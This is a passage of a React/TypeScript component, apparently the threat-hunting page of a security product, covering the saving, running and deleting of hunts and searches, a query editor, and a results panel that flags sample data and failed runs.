      // Nothing to save as an NL hunt; route to the legacy raw-query
      // saver so the button is never inert.
      await handleSaveSearch();
      return;
    }
    const name = window.prompt(t('hunt.nameHuntPrompt'), nlSubmittedQuery.slice(0, 80));
    if (!name?.trim()) return;
    try {
      const saved = await savedHuntsApi.create({
        name: name.trim(),
        nl_query: nlSubmittedQuery,
        language: 'esql',
      });
      toast.success(t('hunt.savedHuntNamed', { name: saved.name }));
      void savedHuntsState.mutate();
      setActiveSavedHuntId(saved.id);
    } catch (err) {
      console.error(err);
      const msg = err instanceof Error ? err.message : t('hunt.couldNotSaveHunt');
      toast.error(msg);
    }
  };

  const handleDelete = async (id: string) => {
    if (!window.confirm(t('hunt.confirmDeleteSearch'))) return;
    try {
      await huntApi.deleteSaved(id);
      if (activeSavedId === id) setActiveSavedId(null);
      toast.success(t('hunt.deleted'));
      void savedState.mutate();
    } catch {
      toast.error(t('hunt.couldNotDeleteSearch'));
    }
  };

  const handleSelect = (s: SavedSearch) => {
    setActiveSavedId(s.id);
    setActiveSavedHuntId(null);
    setHeroDismissed(true);
    setLanguage((s.language as Lang) ?? 'kql');
    setQuery(s.query);
    lastStarter.current = ''; // user-controlled now
    // Re-running is opt-in for raw saved searches (matches the
    // pre-T3.4 behavior); only NL hunts auto-run on select.
  };

  const handleRunSavedHunt = async (h: SavedHunt) => {
    setActiveSavedHuntId(h.id);
    setActiveSavedId(null);
    setHeroDismissed(true);
    setNlSubmittedQuery(h.nl_query);
    setNlInput(h.nl_query);

    // Optimistically populate the editor with the snapshot translation
    // — gives the user something to read instantly while we re-run.
    setLanguage('esql');
    setQuery(h.translated_query.esql || `// ${h.nl_query}`);
    setNlExplanation(h.translated_query.explanation || null);
    lastStarter.current = '';

    try {
      const refreshed = await savedHuntsApi.run(h.id);
      setQuery(refreshed.translated_query.esql || query);
      setNlExplanation(refreshed.translated_query.explanation || null);
      void savedHuntsState.mutate();
    } catch (err) {
      console.error('Saved hunt re-run failed', err);
      // Don't block — fall through to the executor with the snapshot.
    }
    void runHunt({
      languageOverride: 'esql',
      queryOverride: h.translated_query.esql || query,
    });
  };

  const handleDeleteSavedHunt = async (h: SavedHunt) => {
    if (!window.confirm(t('hunt.confirmDeleteHunt', { name: h.name }))) return;
    try {
      await savedHuntsApi.remove(h.id);
      if (activeSavedHuntId === h.id) setActiveSavedHuntId(null);
      toast.success(t('hunt.deleted'));
      void savedHuntsState.mutate();
    } catch (err) {
      console.error(err);
      toast.error(t('hunt.couldNotDeleteHunt'));
    }
  };

  const showHero = !heroDismissed;

  return (
    <div className="space-y-5">
      {/* Hero block — visible on first load or when explicitly recalled. */}
      {showHero ? (
        <NLHero
          value={nlInput}
          onChange={setNlInput}
          onSubmit={submitNLQuery}
          pending={nlPending}
        />
      ) : (
        <div className="flex flex-wrap items-end justify-between gap-3">
          <div className="min-w-0">
            <h1 className="text-xl font-semibold text-fg-primary">{t('hunt.title')}</h1>
            {nlSubmittedQuery ? (
              <p
                className="mt-1 max-w-3xl truncate text-sm text-fg-muted"
                title={nlSubmittedQuery}
              >
                <span className="text-emerald-600 dark:text-emerald-400">{t('hunt.asking')}</span>{' '}
                {nlSubmittedQuery}
              </p>
            ) : (
              <p className="mt-1 text-sm text-fg-muted">
                {t('hunt.pivotSubtitle')}
              </p>
            )}
          </div>
          <div className="flex items-center gap-2 text-xs">
            <button
              onClick={() => setHeroDismissed(false)}
              className="rounded-md border border-surface-border bg-surface-muted px-2.5 py-1 text-xs text-fg-primary transition-colors hover:border-emerald-500/40 hover:text-emerald-600 dark:hover:text-emerald-300"
            >
              {t('hunt.askAnotherButton')}
            </button>
            <span
              className={clsx(
                'inline-flex items-center gap-1.5 rounded-full px-2 py-0.5 ring-1',
                resultSource === 'live'
                  ? 'bg-emerald-500/10 text-emerald-300 ring-emerald-500/30'
                  : 'bg-amber-500/10 text-amber-300 ring-amber-500/30',
              )}
            >
              <span
                className={clsx(
                  'h-1.5 w-1.5 rounded-full',
                  resultSource === 'live' ? 'bg-emerald-400 animate-ping-slow' : 'bg-amber-400',
                )}
              />
              {resultSource === 'live'
                ? t('hunt.liveBackend')
                : resultSource === 'sample'
                  ? t('hunt.sampleData')
                  : t('hunt.noQueryRan')}
            </span>
            {sampleNotice && (
              <p className="mt-1 text-[11px] leading-snug text-amber-300/80">{sampleNotice}</p>
            )}
          </div>
        </div>
      )}

      {llmConfigError ? (
        <LlmNotConfiguredCard message={llmConfigError} />
      ) : null}

      <div className="grid grid-cols-12 gap-5">
        {/* Sidebar: saved hunts (NL) + saved searches (raw). */}
        <aside className="col-span-12 space-y-4 lg:col-span-3">
          <div className="overflow-hidden rounded-xl border border-emerald-500/25 bg-surface-card">
            <div className="flex items-center justify-between border-b border-emerald-500/15 bg-emerald-500/5 px-3 py-2.5">
              <h3 className="text-xs font-semibold tracking-wide text-emerald-700 [[data-theme=dark]_&]:text-emerald-300">
                {t('hunt.savedHuntsHeading')}
              </h3>
              <button
                onClick={() => setHeroDismissed(false)}
                className="text-xs text-emerald-700 hover:text-emerald-800 [[data-theme=dark]_&]:text-emerald-400 [[data-theme=dark]_&]:hover:text-emerald-300"
                title={t('hunt.askAnotherTitle')}
              >
                {t('hunt.askShort')}
              </button>
            </div>
            <SavedHuntsPanel
              items={savedHuntsItems}
              isLoading={savedHuntsState.isLoading}
              error={savedHuntsError}
              selectedId={activeSavedHuntId}
              onRun={handleRunSavedHunt}
              onDelete={handleDeleteSavedHunt}
              onRetry={() => void savedHuntsState.mutate()}
            />
          </div>

          <div className="overflow-hidden rounded-xl border border-surface-border bg-surface-card">
            <div className="flex items-center justify-between border-b border-surface-border px-3 py-2.5">
              <h3 className="text-xs font-semibold tracking-wide text-fg-secondary">
                {t('hunt.savedSearchesHeading')}
              </h3>
              <button
                onClick={() => {
                  setActiveSavedId(null);
                  setActiveSavedHuntId(null);
                  setHeroDismissed(true);
                  setQuery(STARTERS[language]);
                  lastStarter.current = STARTERS[language];
                }}
                className="text-xs text-fg-muted hover:text-fg-primary"
              >
                {t('hunt.newSearch')}
              </button>
            </div>
            <SavedList
              items={savedItems}
              isLoading={savedState.isLoading}
              error={savedError}
              selectedId={activeSavedId}
              onSelect={handleSelect}
              onDelete={handleDelete}
              onRetry={() => void savedState.mutate()}
            />
          </div>
        </aside>

        {/* Main: editor + results */}
        <section className="col-span-12 space-y-4 lg:col-span-9">
          {nlExplanation && (
            <div className="rounded-lg border border-emerald-500/25 bg-emerald-500/5 px-4 py-2.5 text-xs text-emerald-900 [[data-theme=dark]_&]:text-emerald-200">
              <span className="font-semibold tracking-wider text-emerald-700 [[data-theme=dark]_&]:text-emerald-400">
                {t('hunt.translator')}
              </span>{' '}
              {nlExplanation}
            </div>
          )}

          {/* Editor */}
          <div className="overflow-hidden rounded-xl border border-surface-border bg-surface-card">
            <div className="flex flex-wrap items-center gap-2 border-b border-surface-border px-3 py-2">
              {/* Language tabs */}
              <div className="flex rounded-lg border border-surface-border bg-surface-subtle p-0.5">
                {LANGS.map((l) => (
                  <button
                    key={l.id}
                    onClick={() => setLanguage(l.id)}
                    className={clsx(
                      'rounded-md px-2.5 py-1 text-xs font-medium transition-colors',
                      language === l.id
                        ? 'bg-surface-card text-fg-primary shadow-sm ring-1 ring-surface-border'
                        : 'text-fg-muted hover:text-fg-primary',
                    )}
                  >
                    {l.label}
                  </button>
                ))}
              </div>

              {/* Time range */}
              <div className="ms-2 flex items-center gap-1.5 text-xs text-fg-muted">
                <svg className="h-3.5 w-3.5" fill="none" viewBox="0 0 24 24" stroke="currentColor">
                  <path strokeLinecap="round" strokeLinejoin="round" strokeWidth={2} d="M12 6v6h4.5m4.5 0a9 9 0 11-18 0 9 9 0 0118 0z" />
                </svg>
                <select
                  value={preset}
                  onChange={(e) => setPreset(e.target.value)}
                  className="rounded-md border border-surface-border bg-surface-base px-2 py-1 text-xs text-fg-primary focus:border-emerald-500/40 focus:outline-none"
                >
                  {TIME_PRESETS.map((p) => (
                    <option key={p.id} value={p.id}>
                      {t(p.labelKey)}
                    </option>
                  ))}
                </select>
              </div>

              <div className="ms-auto flex items-center gap-2">
                <button
                  onClick={handleSaveNLHunt}
                  className={clsx(
                    'rounded-md border px-3 py-1.5 text-xs font-medium transition-colors',
                    nlSubmittedQuery
                      ? 'border-emerald-500/40 bg-emerald-500/10 text-emerald-800 hover:border-emerald-500/70 hover:bg-emerald-500/20 [[data-theme=dark]_&]:text-emerald-200'
                      : 'border-surface-border bg-surface-hover text-fg-primary hover:bg-surface-subtle',
                  )}
                  title={
                    nlSubmittedQuery ? t('hunt.saveHuntTitle') : t('hunt.saveQueryTitle')
                  }
                >
                  {nlSubmittedQuery ? t('hunt.saveHunt') : t('common.save')}
                </button>
                <button
                  onClick={handleRun}
                  disabled={running || !query.trim()}
                  className={clsx(
                    'flex items-center gap-2 rounded-md px-3.5 py-1.5 text-xs font-semibold transition-colors',
                    running || !query.trim()
                      ? 'cursor-not-allowed bg-surface-hover text-fg-muted'
                      : 'bg-emerald-500 text-emerald-950 hover:bg-emerald-400',
                  )}
                >
                  {running ? (
                    <>
                      <span className="h-3 w-3 animate-spin rounded-full border-2 border-emerald-950 border-t-transparent" />
                      {t('hunt.running')}
                    </>
                  ) : (
                    <>▶ {t('hunt.run')}</>
                  )}
                </button>
              </div>
            </div>

            {/* Keep Monaco on a dark island so light-theme remaps do not wash the editor. */}
            <div data-theme="dark" className="bg-[#0d1117]">
              <MonacoEditor
                height="280px"
                language={LANGS.find((l) => l.id === language)?.monaco ?? 'plaintext'}
                value={query}
                onChange={(v) => setQuery(v ?? '')}
                onMount={(editor) => {
                  editorRef.current = editor;
                }}
                theme="vs-dark"
                options={{
                  minimap: { enabled: false },
                  fontSize: 13,
                  fontFamily:
                    "'JetBrains Mono', 'Fira Code', ui-monospace, monospace",
                  lineNumbers: 'on',
                  scrollBeyondLastLine: false,
                  renderLineHighlight: 'line',
                  smoothScrolling: true,
                  tabSize: 2,
                  wordWrap: 'on',
                }}
              />
            </div>
          </div>

          {/* Results */}
          <div className="overflow-hidden rounded-xl border border-surface-border bg-surface-card">
            <div className="flex flex-wrap items-center justify-between gap-2 border-b border-surface-border px-4 py-2.5">
              <h3 className="text-sm font-semibold text-fg-primary">
                {t('hunt.huntResults')}
                {results && (
                  <span className="ms-2 text-xs font-normal text-fg-muted">
                    {results.tookMs === null
                      ? t('hunt.hitsUnmeasured', {
                          total: results.total.toLocaleString(),
                        })
                      : t('hunt.hitsMeasured', {
                          total: results.total.toLocaleString(),
                          ms: results.tookMs.toLocaleString(),
                        })}
                  </span>
                )}
              </h3>
              {results && results.hits.length > 0 && (
                <button
                  onClick={() =>
                    copyToClipboard(
                      JSON.stringify(results.hits, null, 2),
                      t('hunt.copied'),
                    )
                  }
                  className="text-xs text-fg-muted transition-colors hover:text-fg-primary"
                >
                  {t('hunt.copyAllJson')}
                </button>
              )}
            </div>

            {/* The "Sample data" pill sits in the hero header, which renders
                only once the hero has been dismissed — so pressing Run hunt
                straight away showed generated events with no disclosure at
                all, which is the one path the search endpoint always takes
                today. The marker belongs with the results it describes. */}
            {results && sampleNotice && (
              <p className="border-b border-amber-500/20 bg-amber-500/5 px-4 py-2 text-[11px] leading-snug text-amber-300/90">
                {sampleNotice}
              </p>
            )}

            {running ? (
              <div className="space-y-2 p-4">
                <Skeleton className="h-12 w-full rounded-lg" />
                <Skeleton className="h-12 w-full rounded-lg" />
                <Skeleton className="h-12 w-full rounded-lg" />
              </div>
            ) : runError && !results ? (
              // A hunt that did not run has no result, empty or otherwise.
              // Reporting it as "no matches" would read as a clean estate.
              <ErrorState
                title={t('hunt.huntFailed')}
                description={t('hunt.huntFailedHint')}
                error={runError}
                onRetry={handleRun}
                className="m-4"
              />
            ) : !results ? (
              <EmptyState
                title={t('hunt.pressRun')}
                description={t('hunt.pressRunHint')}
                className="m-3 border-0 bg-transparent py-8"
              />
            ) : results.hits.length === 0 ? (
              <div className="flex flex-col items-center justify-center px-6 py-10">
                <p className="text-sm font-medium text-emerald-700 dark:text-emerald-300">
                  {t('hunt.noMatches')}
                </p>
                <p className="mt-1 text-xs text-fg-muted">
                  {nlSubmittedQuery
                    ? t('hunt.nothingMatchedNl')
                    : t('hunt.nothingMatched')}
                </p>
              </div>
            ) : (
              <ul className="divide-y divide-surface-border">
                {results.hits.map((r) => (
                  <ResultRow key={r.id} result={r} />
                ))}
              </ul>
            )}
          </div>
        </section>
      </div>
    </div>
  );
}
